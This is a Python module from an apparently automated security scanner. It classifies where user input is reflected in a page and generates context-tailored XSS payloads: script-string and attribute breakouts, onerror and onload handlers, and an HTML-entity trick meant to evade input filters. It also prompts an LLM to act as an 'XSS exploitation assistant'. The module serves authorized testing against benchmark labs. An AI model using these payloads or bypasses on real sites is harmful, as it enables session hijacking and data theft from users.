"""LLM-assisted XSS payload escalation — the "suspected -> confirmed" ceiling raiser.

The deterministic probes leave many *suspected* signals: a marker was reflected but our
fixed payload set did not execute (because the reflection lands in a context our defaults
don't break out of — a JS string, a quoted attribute, an HTML comment). This module escalates
exactly those stuck cases: it classifies *where* the input is reflected and produces context-
tailored payloads that still carry the caller's execution marker.

Design contract (keeps recall floor deterministic, only raises the ceiling):
- The LLM only *proposes* payloads; the browser probe still *confirms* execution via the
  unique window marker, so false positives cannot be introduced.
- Every returned payload must contain the exact ``marker_expr`` (the JS that sets the marker);
  proposals that don't are dropped. If no LLM is configured or it errors, a deterministic
  per-context template set is used, so the loop works with or without a model.
"""

from __future__ import annotations

from typing import Any


def classify_reflection_context(body: str, marker: str) -> str:
    """Classify the syntactic context in which ``marker`` appears in ``body``.

    Returns one of: ``js_double_string``, ``js_single_string``, ``js_code``, ``html_comment``,
    ``attribute_double``, ``attribute_single``, ``tag``, ``html_text``, ``unknown``.
    """
    body = body or ""
    idx = body.find(marker)
    if idx < 0:
        return "unknown"
    before = body[:idx]

    if before.rfind("<script") > before.rfind("</script"):
        segment = before[before.rfind("<script"):]
        if segment.count('"') % 2 == 1:
            return "js_double_string"
        if segment.count("'") % 2 == 1:
            return "js_single_string"
        return "js_code"

    if before.rfind("<!--") > before.rfind("-->"):
        return "html_comment"

    if before.rfind("<") > before.rfind(">"):  # inside an open tag
        segment = before[before.rfind("<"):]
        if segment.count('"') % 2 == 1:
            return "attribute_double"
        if segment.count("'") % 2 == 1:
            return "attribute_single"
        return "tag"

    return "html_text"


def _entity_quoted(marker_expr: str) -> str:
    """The same assignment with its string quoting written as an HTML entity.

    A filter that rejects raw characters sees ``&quot;`` and finds nothing to reject; the HTML
    parser decodes it inside an attribute value, so the JavaScript that reaches the engine is
    unchanged. This is the representation gap that has now defeated correct logic four times in
    this project (``{{payload}}`` taken literally, a ``/``-stripping filter, ``%3D%3D``
    padding, whole-response similarity) and it is the same shape: the bytes the filter reads
    are not the bytes the interpreter runs.
    """
    return marker_expr.replace("`", "&quot;")


def _heuristic_payloads(context: str, marker_expr: str) -> list[str]:
    img = f'<img src=x onerror="{marker_expr}">'
    svg = f'<svg onload="{marker_expr}">'
    # `onerror` on an image whose src ends up empty or broken fires during load, and
    # `autofocus`+`onfocus` fires on parse. `onmouseover`, which these two replace, could not
    # fire at all: the probe navigates and fills inputs and never moves a pointer, so that
    # payload occupied a slot it could never use. Nothing here raises the payload count for a
    # context except the entity-quoted variant, which is confined to attribute contexts.
    entity = _entity_quoted(marker_expr)
    table = {
        "js_double_string": [f'";{marker_expr};//', f"</script>{img}", f'"-{marker_expr}-"'],
        "js_single_string": [f"';{marker_expr};//", f"</script>{img}", f"'-{marker_expr}-'"],
        "js_code": [f";{marker_expr};", f"</script>{img}"],
        "html_comment": [f"--><img src=x onerror=\"{marker_expr}\">"],
        "attribute_double": [
            f'"><img src=x onerror="{marker_expr}">',
            f'" onerror="{marker_expr}" x="',
            f'" onerror="{entity}" x="',
        ],
        "attribute_single": [
            f"'><img src=x onerror=\"{marker_expr}\">",
            f"' onerror='{marker_expr}' x='",
            f"' onerror='{entity}' x='",
        ],
        "tag": [f"><img src=x onerror=\"{marker_expr}\">", svg],
    }
    return table.get(context, [img, svg, f"<img src=x onerror='{marker_expr}'>"])


def _context_templates(context: str, marker_expr: str) -> list[str]:
    """The templates written for *this* context, or nothing when there is no such template.

    The distinction matters for how the payload budget is shared. For a context with its own
    entry the template is the observed side - the reflection was measured, and the template is
    known to break out of what was measured - so it is worth taking slots from the model. For
    ``html_text`` and ``unknown`` there is no such template: the fallthrough is a plain
    ``<img>``/``<svg>`` pair that the probe's own default payload list already carries, so
    prepending it would duplicate payloads and spend the model's slots on nothing. Measured:
    doing that cost XBEN-050 its confirmation twice in a row while XBEN-048, whose context does
    have a template, gained one.
    """
    specific = _heuristic_payloads(context, marker_expr)
    generic = _heuristic_payloads("html_text", marker_expr)
    return [] if specific == generic else specific


def _llm_payloads(context: str, marker_expr: str, llm: Any, max_payloads: int) -> list[str]:
    system = (
        "You are an XSS exploitation assistant in an authorized security test. Given the "
        "syntactic context where user input is reflected, return payloads that break out of "
        "that context and execute JavaScript. Respond ONLY as JSON: {\"payloads\": [\"...\"]}."
    )
    user = (
        f"Reflection context: {context}\n"
        f"The JavaScript that must run on success is exactly: {marker_expr}\n"
        f"Every payload MUST embed that exact JavaScript so execution is detectable. "
        f"Return up to {max_payloads} diverse payloads for this context."
    )
    result = llm.generate_json(system, user)
    raw = result.get("payloads") if isinstance(result, dict) else None
    if not isinstance(raw, list):
        return []
    # Only keep payloads that actually carry our detectable marker expression.
    return [str(p) for p in raw if isinstance(p, (str,)) and marker_expr in str(p)]


def escalate_xss_payloads(
    context: str,
    marker_expr: str,
    *,
    llm: Any | None = None,
    max_payloads: int = 6,
) -> list[str]:
    """Return context-tailored XSS payloads: the deterministic set first, then LLM proposals.

    Each payload embeds ``marker_expr`` so a downstream browser probe confirms execution
    deterministically. LLM proposals are validated (must contain ``marker_expr``).

    The deterministic templates used to be a *fallback*, reached only when no model was wired
    or the model failed. With a model configured they therefore never ran: XBEN-048's
    escalation reported ``context=attribute_double +6 payloads``, all six from the LLM, so the
    one template written for exactly that context and that lab's filter was never tried. That
    is the second of this project's recurring defects - guessed work displacing observed work -
    and the templates are the observed side: the context was *measured* from the reflection,
    and the template for it is known to break out of it.

    So they are unioned, deterministic first, rather than chosen between. ``max_payloads`` is
    unchanged, so this costs no additional page load; it changes which payloads fill the budget
    when both sources have something to offer.
    """
    deterministic = _context_templates(context, marker_expr)
    proposed: list[str] = []
    if llm is not None:
        try:
            proposed = _llm_payloads(context, marker_expr, llm, max_payloads)
        except Exception:
            proposed = []

    # With neither a context template nor a model proposal there would be nothing to try, and
    # the contract is that this works with or without a model. The generic pair is the floor.
    chosen = [*deterministic, *proposed] or _heuristic_payloads(context, marker_expr)

    deduped: list[str] = []
    for payload in chosen:
        if payload and payload not in deduped:
            deduped.append(payload)
    return deduped[:max_payloads]
